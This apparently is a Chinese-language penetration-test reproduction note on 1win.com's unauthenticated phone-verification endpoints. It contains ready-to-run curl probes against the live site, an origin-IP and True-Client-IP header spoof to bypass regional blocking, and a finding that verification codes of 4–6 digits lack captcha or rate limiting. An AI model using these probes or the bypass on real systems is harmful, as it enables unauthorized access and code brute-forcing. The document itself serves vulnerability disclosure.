# 1win /api/VERIFICATION/phone-*-without-user 防护缺口复现

## 定性一句话
三个「免用户」手机验证端点在前端声明 `authorization: optional` 且服务端确实按 optional 执行（零凭据可达）；其中**校验类**的 `phone-confirm-without-user` / `phone-info-without-user` 未纳入 captcha / 反滥用闸门，而**同族发短信**的 `phone-verify-without-user` 有独立拦截（403 request.blocked）。同时空 body 会把 class-validator 内部校验契约明文回显。medium：纵深缺陷，**不是**已证明的账号接管。

## 前置条件
- 公网可达 `https://1win.com`。首选 IPv6 CF 链路（`curl -6`），或源站直连 `--resolve 1win.com:443:82.198.43.15`（备选 `82.198.44.15`）。
- `curl` 必须 `--noproxy '*'`（走环境 mitm 代理该域会 TLS 异常/改写响应 = 全阴性假结论）。
- 零 Cookie、零 Authorization、零 h 参数。串行 ≤1 req/s。
- 源站链路需带 `-k`（证书与域名常不匹配）并补 `-H 'True-Client-IP: 77.88.55.88'`（源站无条件采信该头，可绕地区硬封；见 kb「1win 源站直连」条目）。
- 若 IPv4 出口被 IP 级硬封（403 + 13B + `x-cut-me-mick`），改走 IPv6 干净链路。

## 静态契约（可选，先看前端怎么声明）
前端 SPA 的 chunk 里三处 `authorization` 声明（chunk 文件名带 hash 会轮换，用 grep 定位而不是抄死路径）：
```bash
# 从首页 HTML 取 <script src>，逐个抓下来 grep；关键字：
#   phone-verify-without-user / phone-confirm-without-user / phone-info-without-user
grep -o 'authorization:"[a-z]*"' hooks-*.js      # 期望见到 optional
# 对照组（同一 bundle 内的登录版）：/VERIFICATION/phone-verify|phone-confirm|phone-info
#   → authorization:"required"
```
语义：`phone-verify-without-user` 对应 `user/verify-phone-without-user`，`phone-confirm-without-user` 对应 `user/confirm-phone-without-user`，`phone-info-without-user` 对应 `user/phone-info-without-user`，三者 `authorization: optional`。
前端 `regId` 由客户端生成：`Q({country:'',phone:'',regId:crypto.randomUUID()})`；captcha 只在服务端回 `verification.phone.need_captcha` 时才条件性附加 —— 这是暴露面大小的决定因素。

## 四步判据（缺一步就会误判）

```bash
T=https://1win.com
SRC=(--resolve 1win.com:443:82.198.43.15 -H 'True-Client-IP: 77.88.55.88')
J='Content-Type: application/json'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
```

### ① 空 body 建基线：内部校验契约明文回显（证明 DTO 层无人机前置）
```bash
curl -sk --noproxy '*' "${SRC[@]}" -A "$UA" -H "$J" -X POST -d '{}' \
  "$T/api/VERIFICATION/phone-info-without-user" -w '\n[%{http_code} %{size_download}B]\n'
# 期望 → 422 / 115B
# {"error":{"message":"isNotEmpty(data.regId): regId should not be empty; isUuid(data.regId): regId must be a UUID"}}

curl -sk --noproxy '*' "${SRC[@]}" -A "$UA" -H "$J" -X POST -d '{}' \
  "$T/api/VERIFICATION/phone-confirm-without-user" -w '\n[%{http_code} %{size_download}B]\n'
# 期望 → 422 / 355B，逐字回显：
# ...isNotEmpty(data.regId); isUuid(data.regId); isNotEmpty(data.code); isString(data.code);
#    maxLength(data.code): code must be shorter than or equal to 6 characters;
#    minLength(data.code): code must be longer than or equal to 4 characters
```
判据：**422 + class-validator 原文**。这同时给出了字段名（`data.regId` / `data.code`）、类型约束（UUID）和验证码长度上下限（4–6 位）——无需任何身份。

### ② 补齐 DTO：匿名 200，证明 authorization:optional 被服务端真实执行
```bash
curl -sk --noproxy '*' "${SRC[@]}" -A "$UA" -H "$J" -X POST \
  -d '{"regId":"3f2b8c14-9d7e-4a61-b0c5-8e1d2f7a9c33"}' \
  "$T/api/VERIFICATION/phone-info-without-user" -w '\n[%{http_code} %{size_download}B]\n'
# 期望 → 200 / 2B  {}
```
判据：**200 + `{}`**。空对象不是错误，说明已越过 DTO 并走到业务层（该 regId 不存在 → 业务层返回空/查无）。

### ③ 校验端点直达业务层，且无 captcha / 无限速
```bash
curl -sk --noproxy '*' "${SRC[@]}" -A "$UA" -H "$J" -X POST \
  -d '{"regId":"3f2b8c14-9d7e-4a61-b0c5-8e1d2f7a9c33","code":"1234"}' \
  "$T/api/VERIFICATION/phone-confirm-without-user" -w '\n[%{http_code} %{size_download}B]\n'
# 期望 → 400 / 88B
# {"error":{"message":"verification.user.not_found","code":"verification.user.not_found"}}
# code 换成 "123456" → 同结果
```
判据：**400 + `verification.user.not_found`**（业务错误，不是 403 captcha / 不是 429）。复测两次（`1234` / `123456`）均同形 → 未触发风控，未要求 captcha，未要求 Cookie/Authorization。
⚠️ 到此为止即可定案。继续做 4–6 位 code 的真实枚举属高风险动作，不要在无有效 regId 归因、无书面授权的情况下做。

### ④ 关键对照：同族发短信端点有反滥用层（证明是"漏挂"而非"整族无防护"）
```bash
curl -sk --noproxy '*' "${SRC[@]}" -A "$UA" -H "$J" -X POST \
  -d '{"regId":"3f2b8c14-9d7e-4a61-b0c5-8e1d2f7a9c33","phone":"79001239988","country":"RU"}' \
  "$T/api/VERIFICATION/phone-verify-without-user" -w '\n[%{http_code} %{size_download}B]\n'
# 期望 → 403 / 101B
# {"error":{"message":"request.blocked","error":"Forbidden","statusCode":403,"code":"request.blocked"}}
```
加 `Origin` / `Referer` / `X-Requested-With` 三组浏览器头变体同样 403 —— 不是缺头导致的假阳性。

## 响应体指纹速查（用字节数+code 分辨防护层，比看文案快）
| 现象 | 状态 | 字节 | code |
|---|---|---|---|
| DTO 校验失败（契约泄露） | 422 | 115 / 355 | —（class-validator 原文） |
| 匿名穿过 DTO（info） | 200 | 2 | —（`{}`） |
| 业务层：用户不存在（confirm） | 400 | 88 | `verification.user.not_found` |
| 反滥用拦截（verify 族） | 403 | 101 | `request.blocked` |
| captcha 硬门 | 403 | 141 | `verification.phone.need_captcha`（另有 `captcha.required` 形态） |
| 通用坏请求 | 400 | 146 / 133 | `common.badRequest` |

## 失败时的常见原因（按命中率排序）
1. **走代理**：未加 `--noproxy '*'` → TLS 握手失败或响应被改写，全程 000/空。这是第一假阴性来源。
2. **IPv4 出口被 IP 级硬封**：403 + 13B + 响应头 `x-cut-me-mick`。换 `-6` IPv6 链路，或走源站 `--resolve` + `True-Client-IP`。
3. **源站链路没带 `-k`**：证书与域名不匹配 → 直接失败。
4. **只打前端域判定**：某些 `/api/USER-SERVICE-API/*` 路径在前端域是 404，需确认端点前缀。本条三个 VERIFICATION 端点在 `1win.com` 主域直接可达，无需换域。
5. **把 422 当成"被拦"**：422 恰恰是**未**被人机闸门拦下的证据 —— 请求已经进入 DTO 层并拿到了内部规则。真正的闸门是 403 + `request.blocked` / `verification.phone.need_captcha`。
6. **chunk hash 变了就以为契约消失**：前端 chunk 文件名随构建轮换，别抄死 `hooks-<hash>.js`，用 endpoint 字符串 grep 定位当前 bundle。

## 影响与边界（诚实标注，勿升级结论）
- 已证明：三个 without-user 端点前端声明且实测 `authorization: optional`，零凭据可达；confirm/info 越过 DTO 直达业务层；`code` 允许长度仅 4–6 位；confirm 连续 2 次返回业务错误而非限速/封禁，全程无 captcha 要求；同族 verify 端点有独立反滥用层 → 防护不一致。
- 未证明：① 4–6 位 code 的真实凭据强度（无有效 regId 归因；该动作本身高风险，未执行）；② confirm 端点的服务端尝试次数上限（仅 2 次样本）；③ 有效 regId → 手机号/账号接管链条。
- 因此定级 **medium**：「敏感端点缺 captcha/反滥用闸门 + 内部校验契约回显 + 与同族 verify 端点防护不一致」的纵深缺陷。
- 另：register 的 `captcha.required` 是硬门（`captchaResponseV4` 一出现即 400；未知字段/弱密码/非法邮箱却仍 403，说明闸门挂在 DTO 之后），该结论独立成立，本条不重复主张 register 可绕过。